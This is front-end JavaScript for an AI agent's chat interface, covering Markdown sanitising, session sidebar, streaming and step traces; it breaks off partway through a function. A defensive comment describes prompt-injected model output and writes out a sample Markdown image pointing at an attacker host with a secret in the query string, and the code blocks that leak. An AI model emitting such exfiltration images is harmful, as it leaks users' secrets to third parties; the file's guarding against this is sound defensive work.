(function () {
  'use strict';

  // ---------------------------------------------------------------------
  // Markdown rendering: marked -> highlight.js (per code block) -> DOMPurify
  // ---------------------------------------------------------------------

  function escapeHtml(s) {
    return s.replace(/[&<>"']/g, (c) => ({
      '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;',
    }[c]));
  }

  const IMAGE_EXTENSIONS = /\.(png|jpe?g|gif|webp|svg|bmp|avif|ico)$/i;
  function isImageFilename(name) {
    return IMAGE_EXTENSIONS.test((name || '').split(/[?#]/)[0]);
  }

  // Every current event producer builds ev.url server-side from a fixed
  // template (a coolton file-server link, a whiteboard/desktop-stream URL),
  // so there's no live path from model output to here today — but
  // Surface.post_embed/post_image/post_file_link are public methods, and an
  // unvalidated string handed straight to iframe.src/a.href/img.src is one
  // future tool call away from a "javascript:" URL executing in this page's
  // origin. Only ever assign a value this has approved.
  function safeUrl(url) {
    if (typeof url !== 'string' || !url) return '';
    try {
      const resolved = new URL(url, window.location.href);
      return (resolved.protocol === 'http:' || resolved.protocol === 'https:') ? url : '';
    } catch (e) {
      return '';
    }
  }

  const mdRenderer = new marked.Renderer();
  mdRenderer.code = function (code, infostring) {
    const lang = (infostring || '').trim().split(/\s+/)[0];
    let html;
    try {
      if (lang && window.hljs && hljs.getLanguage(lang)) {
        html = hljs.highlight(code, { language: lang }).value;
      } else if (window.hljs) {
        html = hljs.highlightAuto(code).value;
      } else {
        html = escapeHtml(code);
      }
    } catch (e) {
      html = escapeHtml(code);
    }
    return `<pre><code class="hljs language-${lang || ''}">${html}</code></pre>`;
  };
  marked.setOptions({ gfm: true, breaks: false, renderer: mdRenderer });

  // ---------------------------------------------------------------------
  // Emoji shortcodes (:tada:, :white_check_mark:, ...) -> real Unicode glyphs.
  // Slack renders these inline; a bare browser doesn't, so the map does it here.
  // ---------------------------------------------------------------------

  let EMOJI_MAP = null;
  const emojiMapReady = fetch('/static/vendor/emoji-map.json')
    .then((r) => r.json())
    .then((m) => { EMOJI_MAP = m; })
    .catch(() => { EMOJI_MAP = {}; });

  // Not every standard Slack emoji (e.g. custom workspace emoji) resolves to
  // Unicode. cachet.dunkirk.sh mirrors Slack's custom emoji by name and
  // redirects /emojis/<name>/r to the actual image.
  const CUSTOM_EMOJI_URL = (name) => `https://cachet.dunkirk.sh/emojis/${encodeURIComponent(name)}/r`;

  function emojiFor(name) {
    if (!EMOJI_MAP) return null;
    const key = name.toLowerCase();
    if (EMOJI_MAP[key]) return EMOJI_MAP[key];
    const swapped = key.includes('-') ? key.replace(/-/g, '_') : key.replace(/_/g, '-');
    return EMOJI_MAP[swapped] || null;
  }

  function convertShortcodes(text) {
    if (!EMOJI_MAP || !text) return text;
    return text.replace(/:([a-z0-9_+\-]+):/gi, (match, name) => emojiFor(name) || match);
  }

  // Same as convertShortcodes, but for rendered HTML: unresolved names become an
  // <img> for a custom emoji instead of staying as ":name:". Runs after Markdown,
  // only on text outside tags and code, so a code block shows its colons as
  // written; a shortcode touching a digit (the ":05:" in 14:05:33) is a time,
  // not an emoji, and an unknown all-digit name is never a custom emoji.
  const SHORTCODE_IN_TEXT = /(?<![0-9]):([a-z0-9_+\-]+):(?![0-9])/gi;
  function convertShortcodesHTML(html) {
    if (!EMOJI_MAP || !html) return html;
    return html.split(/(<pre[\s\S]*?<\/pre>|<code[\s\S]*?<\/code>|<[^>]*>)/i).map((part, i) => (i % 2 ? part
      : part.replace(SHORTCODE_IN_TEXT, (match, name) => {
        const glyph = emojiFor(name);
        if (glyph) return glyph;
        if (/^[0-9]+$/.test(name)) return match;
        return `<img class="emoji-img" src="${CUSTOM_EMOJI_URL(name)}" alt="${match}" title="${match}">`;
      }))).join('');
  }

  // Model output can carry an image built to leak something (a prompt-injected
  // `![](https://attacker.example/?q=<secret>)`): rendering it makes the browser fetch
  // that URL. Only images from here, custom emoji and inline data load; any other
  // image becomes a plain link to it.
  const LOADABLE_IMAGE_ORIGINS = new Set([window.location.origin, 'https://cachet.dunkirk.sh']);
  function isLoadableImage(src) {
    try {
      const url = new URL(src || '', window.location.href);
      return url.protocol === 'data:' || LOADABLE_IMAGE_ORIGINS.has(url.origin);
    } catch (e) {
      return false;
    }
  }

  function renderMarkdown(text, opts) {
    const raw = convertShortcodesHTML(marked.parse(text || '', (opts && opts.breaks) ? { breaks: true } : undefined));
    // A <template> parses without loading anything, so blocked images never fetch.
    const template = document.createElement('template');
    template.innerHTML = DOMPurify.sanitize(raw, { ADD_ATTR: ['target', 'rel'] });
    template.content.querySelectorAll('img').forEach((img) => {
      if (isLoadableImage(img.getAttribute('src'))) return;
      const link = document.createElement('a');
      link.href = safeUrl(img.getAttribute('src')) || '#';
      link.textContent = img.getAttribute('alt') || 'image';
      img.replaceWith(link);
    });
    return template.innerHTML;
  }

  function linkifyExternal(container) {
    container.querySelectorAll('a[href]').forEach((a) => {
      a.setAttribute('target', '_blank');
      a.setAttribute('rel', 'noopener noreferrer');
    });
  }

  function fmtElapsed(seconds) {
    if (seconds < 1) return `${Math.round(seconds * 1000)}ms`;
    if (seconds < 60) return `${seconds.toFixed(1)}s`;
    return `${Math.floor(seconds / 60)}m${Math.round(seconds % 60)}s`;
  }

  function fmtClock(ts) {
    if (!ts) return '';
    return new Date(ts * 1000).toTimeString().slice(0, 5); // HH:MM
  }

  function fmtSidebarTime(ts) {
    if (!ts) return '';
    const d = new Date(ts * 1000);
    const now = new Date();
    if (d.toDateString() === now.toDateString()) return d.toTimeString().slice(0, 5);
    const year = d.getFullYear() === now.getFullYear() ? undefined : 'numeric';
    return d.toLocaleDateString(undefined, { month: 'short', day: 'numeric', year });
  }

  // coolton's own status vocabulary, from its system prompt — reused here so the
  // UI names each step the same way the agent does.
  const MARKERS = { in_progress: '◐', complete: '●', error: '✕' };
  const UNTITLED = 'Untitled session';

  // ---------------------------------------------------------------------
  // DOM refs
  // ---------------------------------------------------------------------

  const $ = (id) => document.getElementById(id);
  const appEl = $('app');
  const drawerToggle = $('drawerToggle');
  const backdrop = $('backdrop');
  const convoListEl = $('conversationList');
  const userFooterEl = $('userFooter');
  const newConvoBtn = $('newConversationBtn');
  const statusTitleEl = $('statusTitle');
  const statusStateEls = [$('statusStateHeader'), $('statusStateComposer')];
  const transcriptEl = $('transcript');
  const emptyStateEl = $('emptyState');
  const composerEl = $('composer');
  const composerInput = $('composerInput');
  const sendBtn = $('sendBtn');
  const stopBtn = $('stopBtn');
  const attachBtn = $('attachBtn');
  const fileInput = $('fileInput');
  const attachmentTray = $('attachmentTray');
  const tplUserMessage = $('tpl-user-message');
  const tplTurn = $('tpl-turn');
  const tplSpineNode = $('tpl-spine-node');

  // ---------------------------------------------------------------------
  // State
  // ---------------------------------------------------------------------

  let me = null;
  let currentConversationId = null;
  let stopStream = null; // ends the current connectStream: its socket, reconnects and listeners
  let selectionCount = 0; // selectConversation calls so far, to drop a load something newer replaced
  let activeTurnEl = null;
  let spineNodeByStepId = new Map();
  let stepStartTs = new Map();
  let messageElBySeq = new Map();
  let pendingAttachments = []; // [{id, url, name, mime, size}]
  let isWorking = false;
  let isStopping = false;
  // Messages shown the moment they're sent, before the server echoes them back as
  // user_message events: [{text, userNode, turnNode, failed}]. The turn row each one
  // opened ("Thinking…") becomes the real turn when turn_start (or anything else that
  // needs a turn) arrives.
  let pendingSends = [];
  let pendingTurnEl = null;
  let policyConsented = null; // from /api/me; the opt-in card asks until this is true

  // ---------------------------------------------------------------------
  // API helpers
  // ---------------------------------------------------------------------

  async function api(path, opts) {
    const resp = await fetch(path, { credentials: 'same-origin', ...opts });
    if (resp.status === 401) {
      window.location.href = '/oauth/login';
      throw new Error('unauthenticated');
    }
    return resp;
  }

  async function apiJson(path, opts) {
    const resp = await api(path, opts);
    if (!resp.ok) throw new Error(`${path} -> ${resp.status}`);
    return resp.json();
  }

  function icon(id, className) {
    const svg = document.createElementNS('http://www.w3.org/2000/svg', 'svg');
    svg.setAttribute('class', className || 'icon');
    svg.setAttribute('viewBox', '0 0 24 24');
    const use = document.createElementNS('http://www.w3.org/2000/svg', 'use');
    use.setAttribute('href', `#${id}`);
    svg.appendChild(use);
    return svg;
  }

  // ---------------------------------------------------------------------
  // Sidebar / conversations
  // ---------------------------------------------------------------------

  async function loadMe() {
    me = await apiJson('/api/me');
    userFooterEl.innerHTML = '';
    const img = document.createElement('img');
    img.src = me.avatar_url;
    img.alt = '';
    const name = document.createElement('span');
    name.textContent = me.display_name;
    const settingsBtn = document.createElement('button');
    settingsBtn.type = 'button';
    settingsBtn.className = 'footer-settings';
    settingsBtn.title = 'Settings';
    settingsBtn.setAttribute('aria-label', 'Settings');
    settingsBtn.appendChild(icon('i-gear'));
    settingsBtn.addEventListener('click', () => { closeDrawer(); window.CooltonSettings.open(); });
    userFooterEl.append(img, name, settingsBtn);
    policyConsented = !!me.policy_consent;
    setTraceStyle(me.trace_style);
  }

  // Session search: the server looks through titles, your messages and coolton's
  // replies (web/conversation_log.py search_conversations). An empty box is the full list.
  const sessionSearchEl = $('sessionSearch');
  let searchTimer = null;
  let searchSeq = 0;

  function searchQuery() { return (sessionSearchEl.value || '').trim(); }

  async function runSessionSearch() {
    const q = searchQuery();
    const mine = ++searchSeq;
    if (!q) { await loadConversations(); return; }
    let rows = [];
    try { rows = await apiJson(`/api/conversations/search?q=${encodeURIComponent(q)}`); } catch (e) { rows = []; }
    if (mine !== searchSeq) return; // a newer search is on its way
    convoListEl.innerHTML = '';
    if (!rows.length) {
      const empty = document.createElement('p');
      empty.className = 'session-empty';
      empty.textContent = 'No sessions match.';
      convoListEl.appendChild(empty);
      return;
    }
    for (const row of rows) {
      const item = buildSessionItem(row);
      if (row.snippet) {
        const snip = document.createElement('span');
        snip.className = 'session-item-snippet';
        snip.textContent = row.snippet;
        item.querySelector('.session-open').appendChild(snip);
      }
      convoListEl.appendChild(item);
    }
  }

  sessionSearchEl.addEventListener('input', () => {
    clearTimeout(searchTimer);
    searchTimer = setTimeout(runSessionSearch, 250);
  });
  sessionSearchEl.addEventListener('keydown', (e) => {
    if (e.key === 'Escape' && sessionSearchEl.value) { sessionSearchEl.value = ''; runSessionSearch(); }
  });

  async function loadConversations(selectId, selectOpts) {
    if (searchQuery() && !selectId) { await runSessionSearch(); return; }
    if (selectId && searchQuery()) sessionSearchEl.value = ''; // opening one shows the full list again
    const rows = await apiJson('/api/conversations');
    convoListEl.innerHTML = '';

    if (!rows.length) {
      const empty = document.createElement('p');
      empty.className = 'session-empty';
      empty.textContent = 'No sessions yet.';
      convoListEl.appendChild(empty);
    }

    for (const row of rows) {
      convoListEl.appendChild(buildSessionItem(row));
    }

    if (selectId && rows.some((r) => r.id === selectId)) {
      await selectConversation(selectId, selectOpts);
    } else if (selectId) {
      // The URL (bookmark, reload, back/forward) pointed at a session that no
      // longer exists or isn't ours — draft, not a silent 404. Scrub the
      // stale id out of the address bar rather than leaving it pointed at
      // something that isn't actually what's on screen.
      showDraftState({ skipHistory: true });
      history.replaceState(null, '', location.pathname);
    } else if (currentConversationId && rows.some((r) => r.id === currentConversationId)) {
      markSidebarActive(currentConversationId);
    } else if (!currentConversationId) {
      // No id in the URL and nothing already open: this is "/" itself, which
      // is the same starting point as clicking New session, not a jump into
      // whatever session happens to be most recent.
      showDraftState({ skipHistory: true });
    }
  }

  function buildSessionItem(row) {
    const item = document.createElement('div');
    item.className = 'session-item';
    item.dataset.id = row.id;
    const title = (row.title || '').trim();
    if (!title) item.classList.add('untitled');
    if (row.id === currentConversationId) item.classList.add('active');
    if (row.working) item.classList.add('working');

    const open = document.createElement('button');
    open.type = 'button';
    open.className = 'session-open';

    const titleEl = document.createElement('span');
    titleEl.className = 'session-item-title';
    titleEl.textContent = title || UNTITLED;

    const timeEl = document.createElement('span');
    timeEl.className = 'session-item-time';
    timeEl.textContent = fmtSidebarTime(row.updated_at);

    open.append(titleEl, timeEl);
    open.addEventListener('click', () => { selectConversation(row.id); closeDrawer(); });

    const live = document.createElement('span');
    live.className = 'session-item-live';
    live.title = 'coolton is working in this session';

    const del = document.createElement('button');
    del.type = 'button';
    del.className = 'session-delete';
    del.title = 'Delete this session';
    del.setAttribute('aria-label', `Delete ${title || UNTITLED}`);
    del.appendChild(icon('i-trash'));

    // Deleting a transcript is not undoable, so it asks — in the row itself,
    // where the thing being deleted is, rather than in a browser dialog.
    const confirmBar = document.createElement('div');
    confirmBar.className = 'session-confirm';
    confirmBar.hidden = true;
    const confirmText = document.createElement('span');
    confirmText.textContent = 'Delete?';
    const yes = document.createElement('button');
    yes.type = 'button';
    yes.className = 'confirm-yes';
    yes.textContent = 'Delete';
    const no = document.createElement('button');
    no.type = 'button';
    no.className = 'confirm-no';
    no.textContent = 'Keep';
    confirmBar.append(confirmText, yes, no);

    const closeConfirm = () => {
      confirmBar.hidden = true;
      item.classList.remove('confirming');
      document.removeEventListener('keydown', onKey, true);
    };
    function onKey(e) { if (e.key === 'Escape') closeConfirm(); }

    del.addEventListener('click', () => {
      convoListEl.querySelectorAll('.session-item.confirming').forEach((el) => {
        el.classList.remove('confirming');
        el.querySelector('.session-confirm').hidden = true;
      });
      confirmBar.hidden = false;
      item.classList.add('confirming');
      document.addEventListener('keydown', onKey, true);
      no.focus();
    });
    no.addEventListener('click', closeConfirm);
    yes.addEventListener('click', () => { closeConfirm(); deleteConversation(row.id); });

    item.append(open, live, del, confirmBar);
    return item;
  }

  function markSidebarActive(id) {
    convoListEl.querySelectorAll('.session-item').forEach((b) => {
      b.classList.toggle('active', b.dataset.id === id);
    });
  }

  function markSidebarWorking(id, working) {
    const btn = convoListEl.querySelector(`.session-item[data-id="${CSS.escape(id)}"]`);
    if (btn) btn.classList.toggle('working', working);
  }

  function setSidebarTitle(id, title) {
    const btn = convoListEl.querySelector(`.session-item[data-id="${CSS.escape(id)}"]`);
    if (!btn) return;
    btn.classList.toggle('untitled', !title);
    btn.querySelector('.session-item-title').textContent = title || UNTITLED;
  }

  // Called from the draft state by the first send or upload: what's on screen (the
  // message just sent, the text still being typed) carries over into the new session.
  async function createConversation() {
    const meta = await apiJson('/api/conversations', { method: 'POST' });
    await loadConversations(meta.id, { keepPending: true, fromDraft: true });
    closeDrawer();
    editor.focus(true);
    return meta.id;
  }

  async function deleteConversation(id) {
    try {
      await api(`/api/conversations/${id}`, { method: 'DELETE' });
    } catch (err) {
      console.error('Failed to delete session', err);
      return;
    }
    if (id === currentConversationId) showDraftState();
    await loadConversations();
  }

  function showEmptyState() {
    transcriptEl.innerHTML = '';
    transcriptEl.appendChild(emptyStateEl);
    emptyStateEl.hidden = false;
  }

  // The state "/" and New session both land on: nothing is created (and
  // nothing hits the network) until the first message actually sends — see
  // the composer submit handler, the only place that calls createConversation.
  // What opening a conversation (or the draft state, id null) starts from.
  function resetConversationView(id) {
    currentConversationId = id;
    activeTurnEl = null;
    spineNodeByStepId = new Map();
    stepStartTs = new Map();
    messageElBySeq = new Map();
    isWorking = false;
    isStopping = false;
    updateComposerState();
    updateStatusBar();
  }

  function showDraftState(opts) {
    closeStream();
    selectionCount++;
    saveDraft();
    dropPendingSends();
    resetConversationView(null);
    markSidebarActive(null);
    statusTitleEl.textContent = 'New session';
    showEmptyState();
    loadDraft(null);
    if (!opts || !opts.skipHistory) history.pushState(null, '', location.pathname);
  }

  // A real link, not a script-driven redirect — clicking it is the deliberate
  // action that was missing (see /oauth/logout's comment for why landing on
  // "/" after sign-out silently re-authorized before the user saw anything).
  function renderAuthScreen(message) {
    appEl.hidden = true;
    const screen = document.createElement('div');
    screen.className = 'auth-screen';
    screen.innerHTML = `
      <img src="/static/coolton.png" alt="">
      <p>${message}</p>
      <a href="/oauth/login" class="auth-signin">Sign in</a>
    `;
    document.body.appendChild(screen);
  }

  async function selectConversation(id, opts) {
    closeStream();
    const keepPending = !!(opts && opts.keepPending);
    if (opts && opts.fromDraft) adoptDraftFor(id); else { saveDraft(); loadDraft(id); }
    if (!keepPending) dropPendingSends();
    resetConversationView(id);
    markSidebarActive(id);
    // Bookmarkable, reloadable, and back/forward-able — reloading this exact
    // URL later re-opens this same session (see loadConversations reading it
    // back on init, and the popstate handler for back/forward).
    if (!opts || !opts.skipHistory) {
      history.pushState(null, '', `${location.pathname}?c=${encodeURIComponent(id)}`);
    }

    transcriptEl.innerHTML = '';
    const load = ++selectionCount;
    const data = await apiJson(`/api/conversations/${id}`);
    // Something else was picked (even this same conversation again) while this
    // one loaded: drawing it now would mix it into that view.
    if (load !== selectionCount) return;
    statusTitleEl.textContent = (data.meta && data.meta.title) || UNTITLED;

    let lastSeq = 0;
    for (const ev of data.events) {
      handleEvent(ev, { replay: true });
      lastSeq = Math.max(lastSeq, ev.seq || 0);
    }
    // A turn left open by replay means it's genuinely still running right now.
    if (activeTurnEl) {
      isWorking = true;
      updateComposerState();
      updateStatusBar('working');
      if (!activeTurnEl.querySelector('.spine-node')) setThinking(activeTurnEl);
    }
    if (keepPending && pendingSends.length) {
      // The draft view's messages, wiped by the redraw above: put them back.
      for (const p of pendingSends) {
        transcriptEl.appendChild(p.userNode);
        if (p.turnNode) transcriptEl.appendChild(p.turnNode);
      }
    } else if (!data.events.length) {
      // Same copy as the pre-sign-in empty state (#emptyState in index.html) —
      // an empty conversation isn't a different situation from never having
      // started one, so it shouldn't say something different.
      const empty = emptyStateEl.cloneNode(true);
      empty.removeAttribute('id');
      empty.hidden = false;
      transcriptEl.appendChild(empty);
    }
    scrollToBottom();
    connectStream(id, lastSeq);
  }

  function closeStream() {
    if (stopStream) { stopStream(); stopStream = null; }
  }

  function connectStream(id, after) {
    let lastSeq = after;
    let socket = null;
    let reconnectTimer = null;
    const seenSeqs = new Set();
    // Each stream's listeners used to outlive it: coming back to a conversation
    // and then showing the tab again reopened one socket per earlier visit, and
    // every event rendered once per socket.
    closeStream();
    const stream = new AbortController();
    stopStream = () => stream.abort();
    stream.signal.addEventListener('abort', () => {
      clearTimeout(reconnectTimer);
      if (socket) socket.close();
    });

    function deliver(ev) {
      if (stream.signal.aborted || id !== currentConversationId) return;
      if (ev.seq != null) {
        if (seenSeqs.has(ev.seq)) return;
        seenSeqs.add(ev.seq);
        lastSeq = Math.max(lastSeq, ev.seq);
      }
      if (transcriptEl.querySelector('.empty-state')) transcriptEl.innerHTML = '';
      handleEvent(ev);
      scrollToBottomIfNearBottom();
    }

    // When the socket can't connect (a proxy on the way that drops WebSockets),
    // or every connection dies, the page used to sit frozen until a reload: in
    // between attempts it fetches what it missed instead.
    async function catchUp() {
      try {
        const data = await apiJson(`/api/conversations/${encodeURIComponent(id)}?after=${lastSeq}`);
        for (const ev of data.events || []) deliver(ev);
      } catch (e) { /* the next attempt tries again */ }
    }

    function open() {
      if (stream.signal.aborted || id !== currentConversationId || document.hidden) return;
      const protocol = location.protocol === 'https:' ? 'wss:' : 'ws:';
      socket = new WebSocket(`${protocol}//${location.host}/ws/conversations/${encodeURIComponent(id)}?after=${lastSeq}`);

      socket.onmessage = (msg) => {
        let ev;
        try { ev = JSON.parse(msg.data); } catch (e) { return; }
        deliver(ev);
      };

      socket.onclose = () => {
        if (stream.signal.aborted || id !== currentConversationId) return;
        clearTimeout(reconnectTimer);
        if (document.hidden) return;
        catchUp();
        reconnectTimer = setTimeout(open, 2000);
      };
      socket.onerror = () => socket.close();
    }

    open();

    window.addEventListener('beforeunload', () => {
      clearTimeout(reconnectTimer);
      if (socket) socket.close();
    }, { once: true, signal: stream.signal });
    document.addEventListener('visibilitychange', () => {
      if (document.hidden) {
        clearTimeout(reconnectTimer);
        if (socket && socket.readyState === WebSocket.OPEN) socket.close();
      } else if (id === currentConversationId && (!socket || socket.readyState !== WebSocket.OPEN)) {
        clearTimeout(reconnectTimer);
        open();
      }
    }, { signal: stream.signal });
  }

  function scrollToBottom() {
    transcriptEl.scrollTop = transcriptEl.scrollHeight;
  }

  function scrollToBottomIfNearBottom() {
    const nearBottom = transcriptEl.scrollHeight - transcriptEl.scrollTop - transcriptEl.clientHeight < 140;
    if (nearBottom) scrollToBottom();
  }

  // ---------------------------------------------------------------------
  // Event -> DOM
  // ---------------------------------------------------------------------

  function handleEvent(ev, opts) {
    switch (ev.type) {
      case 'user_message': return renderUserMessage(ev);
      case 'turn_start': return startTurn(ev, opts);
      case 'turn_status': return setTurnStatus(ev, opts);
      case 'step': return handleStep(ev);
      case 'agent_message': return handleAgentMessage(ev);
      case 'turn_end': return endTurn(ev, opts);
      case 'reaction': return handleReaction(ev);
      case 'policy_prompt': return renderPolicyPrompt(ev);
      case 'credentials_request': return renderCredentialsRequest(ev);
      case 'credentials_answered': return markCredentialsAnswered(ev);
      default: return;
    }
  }

  // People write markdown too (the composer sends it), so their messages render the
  // same way coolton's do, keeping single line breaks.
  function fillUserText(node, text) {
    const el = node.querySelector('.row-text');
    el.innerHTML = renderMarkdown(text || '', { breaks: true });
    linkifyExternal(el);
  }

  function renderUserMessage(ev) {
    if (adoptPendingSend(ev)) return;
    const node = tplUserMessage.content.firstElementChild.cloneNode(true);
    node.dataset.seq = ev.seq;
    node.querySelector('.row-time').textContent = fmtClock(ev.ts);

    const img = node.querySelector('.actor-avatar');
    const mine = me && ev.user_id === me.slack_id;
    img.src = mine ? me.avatar_url : `https://cachet.dunkirk.sh/users/${encodeURIComponent(ev.user_id || '')}/r`;
    node.querySelector('.actor-name').textContent = mine ? (me.display_name || 'You') : (ev.user_id || 'Someone');
    fillUserText(node, ev.text);

    const attachEl = node.querySelector('.row-attachments');
    for (const a of ev.attachments || []) attachEl.appendChild(renderAttachmentChip(a));

    transcriptEl.appendChild(node);
    messageElBySeq.set(ev.seq, node);
    // A message sent while a turn is still running is steering, not a new
    // turn — the run in flight folds it in and keeps going, ending with the
    // same turn_end. Only clear activeTurnEl for a genuine new turn, or
    // ensureTurn() spins up a second `.turn.working` row for the rest of the
    // steered turn's events, and the eventual turn_end (which only ever
    // touches activeTurnEl) leaves the first row animating "working" forever.
    if (!activeTurnEl || !activeTurnEl.classList.contains('working')) {
      activeTurnEl = null;
    }
  }

  function renderAttachmentChip(a) {
    const chip = document.createElement('div');
    chip.className = 'attachment-chip';
    if ((a.mime || a.media_type || '').startsWith('image/')) {
      const img = document.createElement('img');
      img.src = a.url || `/api/files/${a.id}`;
      img.alt = a.name || '';
      chip.appendChild(img);
    } else {
      chip.textContent = a.name || a.id;
    }
    return chip;
  }

  function newTurnNode(ts) {
    const node = tplTurn.content.firstElementChild.cloneNode(true);
    node.querySelector('.row-time').textContent = fmtClock(ts);
    node.querySelector('.spine-head').addEventListener('click', () => {
      if (node.classList.contains('thinking')) return;
      node.classList.toggle('steps-collapsed');
    });
    return node;
  }

  // A working turn with no steps yet says "Thinking…" where its step count goes.
  function setThinking(turn) {
    turn.querySelector('.spine-group').hidden = false;
    turn.classList.add('thinking');
    turn.querySelector('.spine-count').textContent = 'Thinking…';
  }

  function takePendingTurn() {
    const node = pendingTurnEl && pendingTurnEl.isConnected ? pendingTurnEl : null;
    pendingTurnEl = null;
    return node;
  }

  function startTurn(ev, opts) {
    const replay = opts && opts.replay;
    let node = replay ? null : takePendingTurn();
    if (!node) {
      node = newTurnNode(ev.ts);
      transcriptEl.appendChild(node);
    }
    node.dataset.seq = ev.seq;
    activeTurnEl = node;
    spineNodeByStepId = new Map();
    stepStartTs = new Map();
    if (replay) return;
    if (!node.querySelector('.spine-node')) setThinking(node);
    isWorking = true;
    isStopping = false;
    updateComposerState();
    updateStatusBar('working');
    markSidebarWorking(currentConversationId, true);
    refreshSidebarMeta();
  }

  function ensureTurn() {
    if (!activeTurnEl) {
      const pending = takePendingTurn();
      if (pending) activeTurnEl = pending;
      else startTurn({ seq: 0, ts: Date.now() / 1000 }, { replay: true });
    }
    return activeTurnEl;
  }

  function setTurnStatus(ev, opts) {
    ensureTurn();
    if (opts && opts.replay) return;
    updateStatusBar('working', ev.text);
  }

  function updateStatusBar(state, text) {
    if (state) isWorking = state === 'working';
    const label = !isWorking ? 'Idle' : isStopping ? 'Stopping…' : convertShortcodes(text || 'Working');
    for (const el of statusStateEls) {
      el.classList.toggle('working', isWorking && !isStopping);
      el.classList.toggle('stopping', isWorking && isStopping);
      el.querySelector('.status-state-text').textContent = label;
    }
  }

  function showSpineGroup(turn) {
    turn.querySelector('.spine-group').hidden = false;
    return turn.querySelector('.spine');
  }

  function updateStepCount(turn) {
    const n = turn.querySelectorAll('.spine-node').length;
    if (!n) return; // still "Thinking…" (or nothing to show)
    turn.classList.remove('thinking');
    turn.querySelector('.spine-count').textContent = `${n} step${n === 1 ? '' : 's'}`;
  }

  function newSpineNode(status, kind) {
    const node = tplSpineNode.content.firstElementChild.cloneNode(true);
    node.dataset.status = status;
    if (kind) node.dataset.kind = kind;
    node.querySelector('.spine-marker').textContent = MARKERS[status] || MARKERS.in_progress;
    return node;
  }

  function handleStep(ev) {
    const turn = ensureTurn();
    const spine = showSpineGroup(turn);

    if (ev.kind === 'model') {
      const node = newSpineNode('complete', 'model');
      node.querySelector('.spine-title').textContent = `Model: ${ev.text}`;
      node.querySelector('.spine-line').disabled = true;
      spine.appendChild(node);
      updateStepCount(turn);
      return;
    }

    if (ev.kind === 'reasoning') {
      const node = newSpineNode('complete', 'reasoning');
      node.querySelector('.spine-title').textContent = 'Thought it through';
      wireSpineToggle(node);
      node.querySelector('.spine-result').textContent = ev.text || '';
      spine.appendChild(node);
      updateStepCount(turn);
      return;
    }

    if (ev.kind === 'tool') {
      let node = spineNodeByStepId.get(ev.step_id);
      if (!node) {
        node = newSpineNode(ev.status, 'tool');
        node.dataset.seq = ev.seq || 0;
        wireSpineToggle(node);
        spine.appendChild(node);
        spineNodeByStepId.set(ev.step_id, node);
        stepStartTs.set(ev.step_id, ev.ts);
        updateStepCount(turn);
      }
      if (ev.args || !node.dataset.label) node.dataset.label = actionLabel(ev.display || ev.tool_name, ev.args);
      node.dataset.status = ev.status;
      node.querySelector('.spine-marker').textContent = MARKERS[ev.status] || MARKERS.in_progress;
      node.querySelector('.spine-title').textContent = ev.display || ev.tool_name;

      if (ev.status === 'in_progress' && ev.args) {
        node.querySelector('.spine-args').innerHTML = renderKvTable(ev.args);
      }
      if ((ev.status === 'complete' || ev.status === 'error') && ev.result !== undefined) {
        const resultEl = node.querySelector('.spine-result');
        resultEl.textContent = typeof ev.result === 'string' ? ev.result : JSON.stringify(ev.result, null, 2);
        const started = stepStartTs.get(ev.step_id);
        if (started) node.querySelector('.spine-time').textContent = fmtElapsed(ev.ts - started);
      }
      renderCompactTrace(turn);
    }
  }

  // ---------------------------------------------------------------------
  // The compact thinking trace (Settings > Display; agent/compact_trace.py
  // draws the same in Slack): a turn's tool calls grouped into a few steps,
  // each named by the status line coolton wrote before them (the ones before
  // its first status line, after the first of them), one line per action,
  // repeats as ×N. It's
  // drawn from the detailed nodes, which stay in the page, so switching the
  // setting redraws past turns too.
  // ---------------------------------------------------------------------

  let traceStyle = 'detailed';
  const SUBJECT_ARGS = ['query', 'command', 'url', 'path', 'file_path', 'pattern', 'name', 'skill_name',
    'channel', 'channel_id', 'user', 'user_id', 'emoji', 'title', 'task'];

  function oneLine(text, max) {
    const flat = String(text || '').replace(/\s+/g, ' ').trim();
    return flat.length <= max ? flat : `${flat.slice(0, max - 1).trimEnd()}…`;
  }

  function actionLabel(display, args) {
    let subject = '';
    if (args && typeof args === 'object') {
      for (const key of SUBJECT_ARGS) {
        const value = args[key];
        if (typeof value === 'string' && value.trim()) {
          subject = key === 'path' || key === 'file_path' ? value.replace(/\/+$/, '').split('/').pop() : value;
          break;
        }
      }
    }
    return oneLine(subject ? `${display}: ${subject}` : display, 90);
  }

  function compactSteps(turn) {
    const items = [...turn.querySelectorAll('.spine-node[data-kind="tool"], .status-line')]
      .sort((a, b) => Number(a.dataset.seq || 0) - Number(b.dataset.seq || 0));
    const steps = [];
    for (const item of items) {
      let step = steps[steps.length - 1];
      if (item.classList.contains('status-line')) {
        const title = oneLine((item.textContent || '').trim().split('\n')[0], 60);
        if (title && (!step || step.title !== title)) steps.push({ title, actions: [], open: false });
        continue;
      }
      const label = item.dataset.label || item.querySelector('.spine-title').textContent;
      if (!step) {
        step = { title: oneLine(label, 60), actions: [], open: false };
        steps.push(step);
      }
      const last = step.actions[step.actions.length - 1];
      if (last && last.label === label) last.count += 1;
      else step.actions.push({ label, count: 1 });
      if (item.dataset.status === 'in_progress') step.open = true;
    }
    return steps.filter((step) => step.actions.length);
  }

  function renderCompactTrace(turn) {
    let box = turn.querySelector('.spine-compact');
    if (traceStyle !== 'compact') {
      if (box) box.replaceChildren();
      return;
    }
    if (!box) {
      box = el('div', 'spine-compact');
      turn.querySelector('.spine').after(box);
    }
    const steps = compactSteps(turn);
    const working = turn === activeTurnEl && isWorking;
    box.replaceChildren(...steps.map((step, i) => {
      const status = step.open || (working && i === steps.length - 1) ? 'in_progress' : 'complete';
      const node = el('div', 'compact-step');
      node.dataset.status = status;
      const head = el('div', 'compact-step-title');
      head.append(el('span', 'spine-marker', MARKERS[status]), el('span', 'compact-step-name', step.title));
      node.append(head);
      // A step named after its one action doesn't list it again under itself.
      const only = step.actions.length === 1 && step.actions[0].count === 1 && step.actions[0].label === step.title;
      if (!only) {
        const list = el('ul', 'compact-actions');
        for (const action of step.actions) {
          list.append(el('li', null, action.count > 1 ? `${action.label} ×${action.count}` : action.label));
        }
        node.append(list);
      }
      return node;
    }));
    if (steps.length) {
      turn.classList.remove('thinking');
      turn.querySelector('.spine-count').textContent = `${steps.length} step${steps.length === 1 ? '' : 's'}`;
    }
  }

  function setTraceStyle(style) {
    traceStyle = style === 'compact' ? 'compact' : 'detailed';
    document.body.classList.toggle('trace-compact', traceStyle === 'compact');
    for (const turn of transcriptEl.querySelectorAll('.turn')) {
      updateStepCount(turn);
      renderCompactTrace(turn);
